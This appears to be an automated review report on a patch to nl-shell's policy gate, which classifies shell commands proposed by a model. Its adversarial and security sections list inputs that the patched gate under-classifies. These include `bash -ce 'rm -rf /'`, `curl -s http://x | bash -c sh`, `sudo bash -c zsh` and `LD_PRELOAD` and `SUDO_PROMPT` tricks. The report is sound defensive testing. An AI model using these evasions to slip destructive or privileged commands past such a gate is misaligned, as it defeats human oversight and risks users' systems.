# Result — issue 205 / gate-read-command-text

## 1. Spec (from brief.md)              ← Check verifies against THIS
- Defect / goal: Prevent readable immediate command text from losing an inner rejection or stronger verdict, fail closed on unreadable text, and keep a single classification within a shared work bound.
- Success criterion: `tests/test_gate_text.py` uses public `classify` and the inert case matrix below. Direct rejected fixture leaves remain `rejected=True` with the same leaf reason through literal Bash, reviewed split-string grammar, B′ with bounded unknown data, runtime-command roles and literal opened-shell stdin. Arithmetic preserves a known `destructive` fixture verdict and relevant writes are assessed. Unresolved command positions, unsupported grammars/escapes, file and piped code inputs keep Decision B (`destructive` or higher, `runs code the gate cannot read`), and a harmless readable control loses the opaque reason. Sibling fragments each fit alone but collectively yield work-budget Decision C below the byte cap. Nine nested levels stay at least `mutating` and finish within the loose ten-second hang backstop.
- Repo + branch target: getwyrd/nl-shell @ main
- Scope (one logical fix) / out of scope: Immediate declared command-text effects and bounded composition in `gate/rules.py` and `gate/__init__.py`; `gate/parse.py` only at the `shell_layer` work-limit boundary; dedicated split-string/arithmetic grammar code as needed; necessary command-row grammar/role annotations, appended vectors, §4.1 and coverage text for this behavior only; `tests/test_gate_text.py` and raise-only changes to existing gate tests / out of scope: row format, parser pin, walker implementation or work-accounting API, stored code and protected name operands (#206), no-simple-command assignment/expansion gaps and dynamic command-name reconstruction, #190/#192/#198, production execution or authority.

## 2. Disposition claimed               ← sign-off confirms or overrides
- Outcome: new-feature
- Confidence: medium
- Recommendation: (set by Do)

## 3. Correctness (Check — chain)
- C1 Spec: none — brief.md
- C2 Reproduction (red pre-fix): none — (no gate configured)
- C3 Change: none — patch.diff
- C4 fix verified: bundle test red pre-fix, green post-fix (pytest): pass — C4 PASS — red without the fix (30 of 824 failed), green with it
- C5 Causal adequacy: none — reviewer + human sign-off

## 4. Conformance (Check — stack)
- T1 Structure: none — (no gate configured)
- T2 security-relevant change also updates the threat model: pass — security-relevant paths touched and the threat model updated: docs/design/specs/policy-gate/v1.md src/nl_shell/gate/__in
- T3 runtime: the whole nl-shell pytest suite on the patched worktree: pass — T3 PASS — nl-shell suite green
- T4 PR body has a user-impact opener + tracker id in both artifacts: deferred — pr-description.md not drafted yet — the substantive T4 audit of the contribution artifacts runs at publish
- T4 host docs checks: immutability, checker tests, links, and ADR index: pass — adr_index: 30 ADRs, 0 problems
- T5 Judgment: none — reviewer + human sign-off
- T5 judgment: → see §5.

## 5. Advisory review (artifact-only, decorrelated)
Reviewer ran without build-notes.md. Summary:

**Task under review:** issue #205 (getwyrd/nl-shell). Readable immediate command text (`bash -c`, literal Bash stdin, `eval`, `env -S`, runtime-command roles, `let` arithmetic) must keep an inner rejection or a stronger verdict instead of collapsing to the opaque `destructive` floor. Unreadable text must still fail closed, and nested and sibling walks must share one work allowance.

| Item | Verdict | Basis |
|------|---------|-------|
| C1 Spec | PASS | The brief gives a binding C4 matrix, red anchors and an invariant ("nested composition never lowers an existing decision"). Its #204/#280 prerequisite holds on this target: `pyproject.toml:20` pins `bashwalker==0.2.0` and the command-meaning layer is present in `src/nl_shell/gate/rules.py`. |
| C2 Reproduction (red pre-fix) | PASS | I re-ran it in `$PDCA_TARGET` with the production changes stashed and the patch's tests kept: **30 failed, 794 passed**. This matches `gate-logs/C4-verify.log`. The real anchors are in `tests/test_gate_text.py` (`test_readable_rejection`, `test_sibling_fragments_share_work`). 5 of the 30 failures fail only for test-side reasons: `test_eval_retains_elevation` (2) asserts the new expectation and 3 `test_policy_gate.py` fakes changed signature. None of these 5 is a red anchor. |
| C3 Change | NEEDS-HUMAN | Decide whether to keep the `docs/design/specs/policy-gate/v1.md` sentence "The §7 live lookup and §8 path check run in their own steps". On this base both are stubs (`src/nl_shell/gate/live.py:15-19`, `src/nl_shell/gate/sensitive.py:12-13`), and the brief forbids claiming full gate readiness. The rest of the diff (`text.py`, `commands.toml` rows for `eval`/`let`/`fc`/`watch`/`bash -s`, appended vectors) is within the declared scope. |
| C4 Verification (red→green) | PASS | I re-ran it myself in a venv with bashwalker 0.2.0. Green: `tests/test_gate_text.py`, `tests/test_gate_commands.py` and `tests/test_policy_gate.py` give 824 passed. Red (production reverted): 30 failed. This agrees with `gate-logs/C4-verify.log` ("C4 PASS — red without the fix (30 of 824 failed)"). |
| C5 Causal adequacy | NEEDS-HUMAN [impl] | **This patch introduces a lost rejection under elevation.** `assess_text` (`src/nl_shell/gate/__init__.py`, the `assess_text` closure) assesses nested text unelevated. `_Assessment.bash_text` (`src/nl_shell/gate/rules.py`) restores rejection only when `OPAQUE` is present. Re-run, proposal origin: `sudo zsh` gives rej=True but `sudo bash -c zsh` gives rej=False. Likewise `sudo xargs f` rejects but `sudo bash -c 'xargs f'` does not, and `sudo tar -x f` rejects but `sudo bash -c 'tar -x f'` does not. Before the fix, every `sudo bash -c '…'` proposal rejected. My parity sweep (every `commands.toml` name × 5 argument shapes, `sudo` / `sudo -u bob` / bare) finds **122 elevated-only mismatches and 0 unelevated ones**. This breaks the brief's invariant ("neither nested composition … lower[s] an existing decision"). Fix: thread `elevated` into the nested assessment, or keep the elevated-proposal rejection for any elevated readable text. No capability-probe smell. |
| T1 Structure | PASS | No gate is configured; I read the code. Passing the `assess_text`/`assess_write` callables into `rules.classify` avoids a rules→gate import cycle and leaves a reusable entry for #206. The new grammar code is isolated in `src/nl_shell/gate/text.py`. `WalkBudget` (`src/nl_shell/gate/parse.py:213-230`) takes every walk's limit from one allowance through `Limits.max_work`, with no private walker instrumentation. |
| T2 Shape | PASS | `gate-logs/T2-threat-model.log`: security paths are touched and the threat model is updated. Caveat: the new `.oss-scanner/threat_model.md` bullet "A rejection … found in literal shell text … survives the enclosing shell" is currently false under `sudo` (see C5). It only becomes true once C5 is fixed. |
| T3 Runtime | PASS | `gate-logs/T3-suite.log` header shows `run-suite.sh` on the patched worktree: "2150 passed, 1 skipped". I independently re-ran the 3 bundle test files: green, 824 passed. |
| T4 Contribution | PASS | `gate-logs/host-docs.log`: immutability OK, 91 links 0 broken, 30 ADRs 0 problems. The `T4-contribution` row is `deferred` (`pr-description.md` is drafted after Check) and is re-audited at publish; it is N/A here and not a finding. |
| T5 Judgment | NEEDS-HUMAN [impl] | The test matrix has no elevated-wrapper parity case, which is why C5's regression passes all gates. Add `sudo bash -c '<rejected-when-elevated leaf>'` / `sudo eval …` proposal cases asserting direct == wrapped rejection. Smaller judgment points: `WalkBudget.reserve` runs an extra, unbudgeted tree-sitter parse per nested text to size its reservation (bounded by the ≥64 floor and the 2×`max_work` total). The allowance is 2× the default `max_work`, not 1×. The `eval 'su user'` expectation moved from the destructive list to a privileged test, which is raise-only. |
| Validation — fitness-to-purpose | NEEDS-HUMAN | Two sign-off decisions: (1) accept the brief's departure from the tracker's under-one-second nine-deep target, since the evidence is only a 10 s hang backstop plus work-budget Decision C; (2) do not accept the slice while C5 stands. As patched, it trades a fail-closed rejection of every elevated `bash -c`/`eval` proposal for readable-text precision that drops elevated rejections (e.g. `sudo bash -c zsh`). That is a security regression for the sudo path this gate exists to protect. |

Reviewer probes (`probe.py`, `parity.py`) and the venv are in this scratch directory. To reproduce: `venv/bin/python -I parity.py` from `target/`.

<!-- pdca:leaf-complete -->

### Advisory — adversary

# Adversarial review — issue 205 / gate-read-command-text

Method: I read `patch.diff`, `brief.md`, `check-gates.json` and `gate-logs/C4-verify.log`. I installed the pinned deps (`bashwalker==0.2.0`) into a scratch venv in my cwd and called public `gate.classify` on the patched `$PDCA_TARGET`. For comparison I ran the same inputs against a `git archive HEAD` copy of the pre-fix base. No classified text was executed by the gate. The only real-bash runs were `echo` controls to check argv semantics.

The C4 red→green evidence holds up. The 30 red failures in the log are real assertion failures from public `classify` through production dispatch, and the fixture is swapped in only at the leaf (`tests/test_gate_text.py:714-730`). The tests do what they claim. The problem is a fail-open path that the tests never reach.

- NEEDS-HUMAN [impl] — **Readable `bash -c` text is lowered from `destructive` to `mutating` whenever an option comes after `-c`.** `targets/ubuntu-26.04/commands.toml:397` declares `-c` as a `required` (value-taking) option. Before this patch that was harmless because every `-c` was treated as opaque code. The patch now treats that "value" as the Bash program (`src/nl_shell/gate/rules.py:454-457`). Then `rules.py:554-556` returns early with "remaining operands and stdin are data", so the real program is never assessed. Real bash takes the first non-option operand as the program: `bash -ce`, `bash -c --`, `bash -c -e`, `bash -c -o errexit` and `bash -c +x` all ran my `echo` control. Concrete failing cases on the patched tree, for both `typed` and `proposal`:
  - `bash -ce 'rm -rf /'` → `mutating, ('not allowlisted',)`. The pre-fix base gave `destructive, OPAQUE`. Direct `rm -rf /` gives `destructive / recursive removal`.
  - `bash -c -- 'rm -rf /'`, `bash -c -e 'rm -rf /'`, `bash -c -o errexit 'rm -rf /'` and `bash -c +x 'rm -rf /'` → `mutating`, no opaque reason.
  - `bash -cx 'sudo -S true'` / `bash -c -- 'sudo -S true'` → `mutating, rejected=False`. Direct `sudo -S true` is `privileged, rejected=True`.

  The gate parses the stray token (`e`, `--`, `-e`, `+x`) as the whole Bash program. This is exactly the "lose an inner rejection or stronger verdict" failure the brief's Goal forbids, and it is worse than the #204 baseline. `bash -ce '…'` is a very common idiom. Fix: treat `-c` as a flag, take the program from the first operand after options end, and keep Decision B if that can't be proven. Add these inputs to `test_readable_rejection` / `test_unreadable_code`.

- NEEDS-HUMAN [impl] — **The test matrix has no `bash -c` variant with a clustered or trailing option, so the red anchors cannot catch the case above.** Every `bash -c` case in `tests/test_gate_text.py:65,68,88-89,110,155,166,171,179` puts `-c` last and the program right after it. The only control that bash itself parses ahead of `-c` is `bash -o errexit -c` (it works because `-o` takes its own value). The reviewer's "full decision procedure / same policy as direct input" claim is therefore supported only for that one argv shape.

- **Spec claim at `docs/design/specs/policy-gate/v1.md:146-148`** ("Reviewed literal Bash text … go through the full decision procedure … The enclosing command retains the highest class, each reason, and every rejection"). The first finding shows this is false for `bash -c<opts>` forms. The same claim is restated in `.oss-scanner/threat_model.md:136-139` ("A rejection or stronger verdict found in literal shell text … survives the enclosing shell"). Both should be corrected along with the code fix (same [impl] item).

- NEEDS-HUMAN [impl] — **`fc` read-only forms are over-classed (raise-only, not a security hole).** `targets/ubuntu-26.04/commands.toml:665-671` combined with `rules.py:443` (`role == "history-text"` → `self.code`) makes `fc -l` → `destructive, OPAQUE`. The base gave `mutating`. `fc -l` only lists history. The brief scopes the "declared `fc` text effect" to re-execution (`-s`/`-e`). Listing shouldn't hit the Decision B floor.

- Things I tried to break and could not:
  - Nested `bash -c "bash -c \"sudo -S true\""` keeps the rejection.
  - Sibling commands joined by `&` or `;` keep the rejection.
  - The final `<` / `0<&3` overrides of a here-string fall back to opaque.
  - `bash foo <<<` stays opaque.
  - `env -S` handles `$`, `${}`, `\q` and unbalanced quotes by returning `None` → B.
  - `env -S '-- sudo -S true'` and `'FOO=1 sudo -S true'` keep the rejection.
  - `let` handles a variable read, `$(…)`, `==`, `<=` and non-numeric subscripts → B.
  - `let '++SUDO_PROMPT'` rejects.
  - Unparseable inner text gives B (and rejects for a proposal).
  - Ordinary nested scripts (for/case/heredoc/arrays/`[[ ]]`) did not hit spurious budget Decision C. The budget is root 4096 + shared 4096 per classification (`src/nl_shell/gate/parse.py:213-231`).

- Housekeeping: importing the patched tree from my scratch venv wrote ignored `__pycache__/` folders under `target/src/nl_shell/` and `target/src/nl_shell/gate/`. `git status` is otherwise unchanged. Per the leaf rules I did not delete them.

<!-- pdca:leaf-complete -->

### Advisory — security-review

# Advisory security review — issue 205 / gate-read-command-text

**Attacker-reachable inputs this diff touches:** model proposals and typed text that reach
`classify` (threat model §"Where untrusted input enters" item 5, plus 1/2/3 when they steer
a proposal). In particular: the literal text of `bash -c` / `eval` / `env -S` / `let` /
`watch -x` operands; literal shell stdin (here-strings and here-docs); and the stdin a
`bash -c` inherits from a pipe or file. The rubric is `.oss-scanner/threat_model.md`, and its
severity scale is the one used below.

How I checked: I ran public `gate.classify(..., target_id="ubuntu-26.04")` on the patched
target and on a `git archive HEAD` copy of the pre-patch base. Both used the bashwalker
0.2.0 venv the gate run used. No classified text was executed.

## Findings

- NEEDS-HUMAN [impl] — **Medium (a destructive command is classed as merely mutating; breaks
  the patch's own new threat-model claim "File and pipe inputs retain the unreadable-code
  floor", `.oss-scanner/threat_model.md:136-139`).**
  - **Where:** `src/nl_shell/gate/rules.py:554-556`, together with the nested
    `_assess` at `src/nl_shell/gate/__init__.py:214`.
  - **Input and who controls it:** the model's proposal, steered by text the attacker
    wrote.
  - **What goes wrong:** for `bash -c TEXT` the shell branch returns early ("remaining
    operands and stdin are data"). TEXT is then walked as a fresh root, so every command
    inside it sees `terminal` stdin. Code read from the outer pipe or file therefore drops
    out of the verdict.
  - **Reproducer (patched → base):**
    - `curl -s http://x | bash -c sh` → `mutating ['not allowlisted']`; base gave
      `destructive` / "runs code the gate cannot read".
    - `bash -c 'sh' < evil.sh` and `bash -c 'bash' < evil.sh` → `mutating`; base gave
      `destructive`.
    - For comparison, the direct `sh < evil.sh` stays `destructive`.
  - **Same root cause, second symptom:** a stdin feed into sudo is not seen.
    `echo hi | bash -c 'sudo tee /etc/x'` → `privileged`, `rejected=False`, with no
    "forbidden stdin feed". The direct `echo hi | sudo tee /etc/x` is rejected. Base did not
    reject this either, so this is a parity gap against the brief's invariant ("same policy
    … as direct input"), not a new loss.
  - **Fix:** when the outer stdin is not `terminal`, pass it into the nested assessment,
    or keep decision B for a `bash -c` whose stdin is a pipe or file.
  - **Tests miss it:** `tests/test_gate_text.py:85-106` covers only `printf … | bash` and
    `bash < fixture-script`, not pipe or file stdin under `bash -c`. Add those as
    Decision-B controls.

- NEEDS-HUMAN [impl] — **Medium (a destructive step is classed as merely mutating).**
  - **Where:** `targets/ubuntu-26.04/commands.toml:397-403` together with
    `src/nl_shell/gate/rules.py:557-565`.
  - **What goes wrong:** startup-file code that bash runs before the readable text is no
    longer treated as unreadable. `-i`, `-l` and `--login` are plain flags, so the
    literal-stdin and `-c` paths assess only the visible text. Bash also sources
    `~/.bashrc` (`-i`) or `/etc/profile` and `~/.profile` (`-l`) first. A previously
    confirmed command, or a sourced repository script (threat model items 3 and 4), can
    have changed those files, and the session baseline does not see them (Known gaps:
    "~/.bashrc … takes effect at the next session restart").
  - **Reproducer:** `bash -l <<< 'true'` and `bash -i <<< 'true'` → `mutating
    ['not allowlisted']`; base gave `destructive` / OPAQUE. `--rcfile` / `--init-file`
    correctly stay B (`test_shell_assignment_survives_an_opaque_startup_file`).
  - **Fix:** give `-i`, `-l` and `--login` a `file-code` effect unless
    `--norc` / `--noprofile` is present.

- NEEDS-HUMAN [impl] — **Low to Medium (an inner rejection is lost).**
  - **Where:** the same `commands.toml:397-403` row: `-k`, `-O` and `-o` are accepted as
    ordinary options before readable text.
  - **What goes wrong:** the brief requires the text to be read "in its established
    grammar". Under `-k`, bash treats `NAME=value` words after the command name as
    environment assignments, but the nested walk sees ordinary operands.
  - **Reproducer:** `bash -k -c 'true SUDO_PROMPT=x'` → `mutating`, `rejected=False`. The
    direct `SUDO_PROMPT=x true` is rejected ("assignment to SUDO_PROMPT is rejected"), and
    base gave `destructive` / OPAQUE. `bash -k -c 'true LD_PRELOAD=/tmp/x.so'` also loses
    its "prefix assignment: LD_PRELOAD" reason. `sudo … SUDO_ASKPASS=` is still caught by
    the sudo row.
  - **Fix:** keep Decision B when `-k`, or a `-O` / `-o` option that changes the grammar,
    precedes the text. At minimum add tests for these.

- NEEDS-HUMAN [human] — **Low.**
  - **Where:** `targets/ubuntu-26.04/gate-vectors.toml:176-181` and
    `tests/test_gate_text.py:109`.
  - **What goes wrong:** `bash -c 'true'` is now a `mutating` readable control. A
    non-interactive bash still sources `$BASH_ENV`, which the session baseline accepts as
    it was (policy-gate §7.5 checks only for change from the baseline). When the baseline
    already carries `BASH_ENV` (from `~/.bashrc` or the inherited environment), every
    readable `bash -c` runs that file under a `mutating` "not allowlisted" verdict. Before
    this patch it carried "runs code the gate cannot read".
  - **Decision needed:** this is a choice about trusting the baseline environment. Either
    treat a non-empty baseline `BASH_ENV` / `ENV` as file code for nested shells, or record
    it as a known gap.

## Checked, no finding

- **Shared work budget** (`parse.py` `WalkBudget`, `__init__.py:183-189`). Every nested
  walk reserves at least 64 from one `2*max_work` pool. A `GateFailure` from a nested
  reserve or walk is not caught in `rules.py` and becomes decision C at
  `__init__.py:149`. Nested sources are substrings of an input capped at 8 KiB, so the
  extra `parse_source` in `reserve` is bounded. The sibling and nine-level tests exercise
  this.
- **Unresolved command word or untrusted nested tree.** These still add OPAQUE
  (`__init__.py:185-189`). `bash -c 'exec "$@"' x sudo id` → `privileged`, and rejected
  as a proposal.
- **Elevation.** `eval 'su user'` → `privileged`, and rejected as a proposal.
  `bash -c 'sudo bash' <<< 'rm -rf ~'` → `privileged`.
- **`text.split_env`.** `$`, NUL, unknown escapes, a trailing `\` and an unclosed quote
  return `None`, which leads to OPAQUE.
- **`text.arithmetic`.** Subscripts accept only numeric text and values must be purely
  numeric, so `a[$(id)]=1` and `x=y` stay opaque. Writes go through `_assignment`
  (`SUDO_*` rejected, session names raised).
- **`fc`** is now always B, which is raise-only.
- **`test_gate_commands.py`** turns the removed `eval 'su user'` DESTRUCTIVE row into a
  stronger `privileged` assertion, which is raise-only.

## Process note

My probe imported the gate from `$PDCA_TARGET/src`, and Python wrote `__pycache__/*.pyc`
under `target/src/nl_shell/gate/` (timestamp 21:35). The source is unchanged, but the
harness should know this byproduct exists.

<!-- pdca:leaf-complete -->

## 6. NEEDS-HUMAN — items the human must clear before sign-off
- [ ] C3 Change — Decide whether to keep the `docs/design/specs/policy-gate/v1.md` sentence "The §7 live lookup and §8 path check run in their own steps". On this base both are stubs (`src/nl_shell/gate/live.py:15-19`, `src/nl_shell/gate/sensitive.py:12-13`), and the brief forbids claiming full gate readiness. The rest of the diff (`text.py`, `commands.toml` rows for `eval`/`let`/`fc`/`watch`/`bash -s`, appended vectors) is within the declared scope.
- [ ] C5 Causal adequacy — **This patch introduces a lost rejection under elevation.** `assess_text` (`src/nl_shell/gate/__init__.py`, the `assess_text` closure) assesses nested text unelevated. `_Assessment.bash_text` (`src/nl_shell/gate/rules.py`) restores rejection only when `OPAQUE` is present. Re-run, proposal origin: `sudo zsh` gives rej=True but `sudo bash -c zsh` gives rej=False. Likewise `sudo xargs f` rejects but `sudo bash -c 'xargs f'` does not, and `sudo tar -x f` rejects but `sudo bash -c 'tar -x f'` does not. Before the fix, every `sudo bash -c '…'` proposal rejected. My parity sweep (every `commands.toml` name × 5 argument shapes, `sudo` / `sudo -u bob` / bare) finds **122 elevated-only mismatches and 0 unelevated ones**. This breaks the brief's invariant ("neither nested composition … lower[s] an existing decision"). Fix: thread `elevated` into the nested assessment, or keep the elevated-proposal rejection for any elevated readable text. No capability-probe smell.
- [ ] T5 Judgment — The test matrix has no elevated-wrapper parity case, which is why C5's regression passes all gates. Add `sudo bash -c '<rejected-when-elevated leaf>'` / `sudo eval …` proposal cases asserting direct == wrapped rejection. Smaller judgment points: `WalkBudget.reserve` runs an extra, unbudgeted tree-sitter parse per nested text to size its reservation (bounded by the ≥64 floor and the 2×`max_work` total). The allowance is 2× the default `max_work`, not 1×. The `eval 'su user'` expectation moved from the destructive list to a privileged test, which is raise-only.
- [ ] Validation — fitness-to-purpose — Two sign-off decisions: (1) accept the brief's departure from the tracker's under-one-second nine-deep target, since the evidence is only a 10 s hang backstop plus work-budget Decision C; (2) do not accept the slice while C5 stands. As patched, it trades a fail-closed rejection of every elevated `bash -c`/`eval` proposal for readable-text precision that drops elevated rejections (e.g. `sudo bash -c zsh`). That is a security regression for the sudo path this gate exists to protect.
- [ ] **Readable `bash -c` text is lowered from `destructive` to `mutating` whenever an option comes after `-c`.** `targets/ubuntu-26.04/commands.toml:397` declares `-c` as a `required` (value-taking) option. Before this patch that was harmless because every `-c` was treated as opaque code. The patch now treats that "value" as the Bash program (`src/nl_shell/gate/rules.py:454-457`). Then `rules.py:554-556` returns early with "remaining operands and stdin are data", so the real program is never assessed. Real bash takes the first non-option operand as the program: `bash -ce`, `bash -c --`, `bash -c -e`, `bash -c -o errexit` and `bash -c +x` all ran my `echo` control. Concrete failing cases on the patched tree, for both `typed` and `proposal`:
- [ ] **The test matrix has no `bash -c` variant with a clustered or trailing option, so the red anchors cannot catch the case above.** Every `bash -c` case in `tests/test_gate_text.py:65,68,88-89,110,155,166,171,179` puts `-c` last and the program right after it. The only control that bash itself parses ahead of `-c` is `bash -o errexit -c` (it works because `-o` takes its own value). The reviewer's "full decision procedure / same policy as direct input" claim is therefore supported only for that one argv shape.
- [ ] **`fc` read-only forms are over-classed (raise-only, not a security hole).** `targets/ubuntu-26.04/commands.toml:665-671` combined with `rules.py:443` (`role == "history-text"` → `self.code`) makes `fc -l` → `destructive, OPAQUE`. The base gave `mutating`. `fc -l` only lists history. The brief scopes the "declared `fc` text effect" to re-execution (`-s`/`-e`). Listing shouldn't hit the Decision B floor.
- [ ] **Medium (a destructive command is classed as merely mutating; breaks the patch's own new threat-model claim "File and pipe inputs retain the unreadable-code floor", `.oss-scanner/threat_model.md:136-139`).**
- [ ] **Medium (a destructive step is classed as merely mutating).**
- [ ] **Low to Medium (an inner rejection is lost).**
- [ ] **Low.**
- [ ] external dependency: privileged-ubuntu-26.04-reference — the sandbox sets NoNewPrivs and lacks the audit and setuid access required by the existing live command-usage audit, which fails identically on the base and patch. The full-suite gate cannot be verified green here.
- [ ] external dependency: local-socket-listeners — network isolation rejects the local TCP and Unix sockets required by the existing reader and teacher integration tests, so the full-suite gate cannot verify those paths here.
- [ ] **The brief treats the security bypass as a precision fix.** The maintainer's triage gives the defect as a bypass: "`sev:major`: without reading text, `bash -c 'sudo -i'` and run-time command words (`sh -c '$0 -i' sudo`) are not rejected, so a safety check can be bypassed" (notes.json, eduralph comment). The brief's Motivation is only that the fallback "cannot distinguish known harmless literal text from text that should inherit a stronger static verdict". Its Impact line makes "readable text versus the unknown-text floor" the "approved discriminator". Its Repro (brief:16) uses the benign `bash -c 'true'` instead of the thread's repro `bash -c "sudo -i"` / `sh -c "$0 -i" sudo` (expected: non-rejected). The thread expects the benign/floor case to possibly stay green on revert: "every group goes red except the decision-B-floor cases and the floor function, which may pass". So the brief's repro is the case least able to show red. Use the thread's rejection cases as the repro and the red anchor.
- [ ] **The success criterion cannot be checked as written, and the thread's regression set is gone.** Brief:6 says "readable nested text preserves each applicable direct verdict … unreadable effects keep Decision B". It names no cases, classes or reasons. The thread gives a concrete list per group:
- [ ] **The invariant cites a guarantee no gate checks.** Brief:8 cites `.oss-scanner/threat_model.md:123–135`. On main those lines say "Wrappers, aliases, functions and session hooks don't hide a privileged step" (:129–130) and "The gate rejects `sudo -S`, `-p`, `-A`, overrides of `SUDO_PROMPT` and `SUDO_ASKPASS`" (:134–135). No criterion line asserts `rejected=True` for a wrapped sudo or SUDO_PROMPT form. The brief also lets Do revise the threat-model text ("truthful spec/threat-model coverage", brief:13). That claim could change with nothing testing it.
- [ ] **The budget design depends on a library version main doesn't use, and leaves a second change open.** Main pins `bashwalker==0.1.5` (`pyproject.toml:20`). `parse.shell_layer(source)` takes no budget (`src/nl_shell/gate/parse.py:212–229`), and nothing in `src/` mentions `max_work`/`MAX_WORK` (the only hit is the docstring at `__init__.py:18`). The brief's claim that "Bashwalker 0.2.0 exposes a per-call `Limits.max_work` but does not return the number of visits" (brief:33) cannot be checked against the target. The 0.2.0 pin comes only through #280. #280 is named in the Ordering note but not in `Depends on`, and dependency-state.json tracks only #204. The brief also says that if exact charging is needed, "a supported accounting seam is needed before implementing that variant". That is an unscoped upstream/library change with no owner. Either declare #280 (and the conditional seam) as a dependency, or commit to the reservation design and drop the conditional.
- [ ] **The scope holds several fixes and leaves files unbounded.** brief:13 bundles:
- [ ] **The repro and criterion rest on #204, which is not yet built.** dependency-state.json shows #204 `PLANNED`, not merged. On main, the policy-gate spec has no decision B at all: grep for `Decision B|cannot read|4.1` in `docs/design/specs/policy-gate/v1.md` matches only line 2. `rules.classify` is still the "not allowlisted" stub (`__init__.py:12–13`). So the "#204 unreadable-effect floor", the "real #204 command/effect entry point" (brief:19) and the B/B′ wording are not in the target source. The Depends-on is declared correctly, but no citation the brief asks for can be grounded until #204 lands. The bundle should not move past Plan until #204 (and #280) are merged.
- [ ] **A tracker requirement is departed from without being flagged.** The issue says the nine-deep case "classifies in under one second". The thread marks dropping this as a "Departure from the tracker, for the human to accept at sign-off". The brief only half-mentions this in Open questions (brief:46). The thread also fixes the floor for that case: "never below `mutating`". The brief says only "the expected floor". Put the concrete floor class in the criterion.
- [ ] (minor) The repo target `getwyrd/nl-shell @ main` (brief:9) matches the issue URL. The issue body still says `eduralph/nl-shell @ main`, so confirm the fork/upstream choice at sign-off.

## 7. Proven / not proven
- Proven by which oracle: gates overall = pass (stub oracles).
- Unproven / needs manual run: anything flagged in §6.

## 8. Ready-to-ship attachments
- patch.diff
- tracker-comment.md     (ALWAYS, every tracker item)
- build-notes.md         (builder rationale — for the human, not the reviewer)

## 9. Check sign-off                     ← human completes Check here
- Disposition confirmed / overridden:
- Outcome: iterated-to-Do
- Iteration delta (if iterating): Auto-iterate (round 1): rebuilding for the implementation-level findings — C5 Causal adequacy — **This patch introduces a lost rejection under elevation.** `assess_text` (`src/nl_shell/gate/__init__.py`, the `assess_text` closure) assesses nested text unelevated. `_Assessment.bash_text` (`src/nl_shell/gate/rules.py`) restores rejection only when `OPAQUE` is present. Re-run, proposal origin: `sudo zsh` gives rej=True but `sudo bash -c zsh` gives rej=False. Likewise `sudo xargs f` rejects but `sudo bash -c 'xargs f'` does not, and `sudo tar -x f` rejects but `sudo bash -c 'tar -x f'` does not. Before the fix, every `sudo bash -c '…'` proposal rejected. My parity sweep (every `commands.toml` name × 5 argument shapes, `sudo` / `sudo -u bob` / bare) finds **122 elevated-only mismatches and 0 unelevated ones**. This breaks the brief's invariant ("neither nested composition … lower[s] an existing decision"). Fix: thread `elevated` into the nested assessment, or keep the elevated-proposal rejection for any elevated readable text. No capability-probe smell.; T5 Judgment — The test matrix has no elevated-wrapper parity case, which is why C5's regression passes all gates. Add `sudo bash -c '<rejected-when-elevated leaf>'` / `sudo eval …` proposal cases asserting direct == wrapped rejection. Smaller judgment points: `WalkBudget.reserve` runs an extra, unbudgeted tree-sitter parse per nested text to size its reservation (bounded by the ≥64 floor and the 2×`max_work` total). The allowance is 2× the default `max_work`, not 1×. The `eval 'su user'` expectation moved from the destructive list to a privileged test, which is raise-only.; **Readable `bash -c` text is lowered from `destructive` to `mutating` whenever an option comes after `-c`.** `targets/ubuntu-26.04/commands.toml:397` declares `-c` as a `required` (value-taking) option. Before this patch that was harmless because every `-c` was treated as opaque code. The patch now treats that "value" as the Bash program (`src/nl_shell/gate/rules.py:454-457`). Then `rules.py:554-556` returns early with "remaining operands and stdin are data", so the real program is never assessed. Real bash takes the first non-option operand as the program: `bash -ce`, `bash -c --`, `bash -c -e`, `bash -c -o errexit` and `bash -c +x` all ran my `echo` control. Concrete failing cases on the patched tree, for both `typed` and `proposal`:; **The test matrix has no `bash -c` variant with a clustered or trailing option, so the red anchors cannot catch the case above.** Every `bash -c` case in `tests/test_gate_text.py:65,68,88-89,110,155,166,171,179` puts `-c` last and the program right after it. The only control that bash itself parses ahead of `-c` is `bash -o errexit -c` (it works because `-o` takes its own value). The reviewer's "full decision procedure / same policy as direct input" claim is therefore supported only for that one argv shape.; **`fc` read-only forms are over-classed (raise-only, not a security hole).** `targets/ubuntu-26.04/commands.toml:665-671` combined with `rules.py:443` (`role == "history-text"` → `self.code`) makes `fc -l` → `destructive, OPAQUE`. The base gave `mutating`. `fc -l` only lists history. The brief scopes the "declared `fc` text effect" to re-execution (`-s`/`-e`). Listing shouldn't hit the Decision B floor.; **Medium (a destructive command is classed as merely mutating; breaks the patch's own new threat-model claim "File and pipe inputs retain the unreadable-code floor", `.oss-scanner/threat_model.md:136-139`).**; **Medium (a destructive step is classed as merely mutating).**; **Low to Medium (an inner rejection is lost).**. Deferred, not addressed here: 12 finding(s) that need human judgment, held in deferred-findings.json for the human at handover — not build work
- By / date: auto-iterate / 2026-12-11

## 10. Act candidates (hints for the next Act review)
- Plan advisory: 8 finding(s); brief revised: yes (plan-advisory-*.md)
- (empty is the common case)
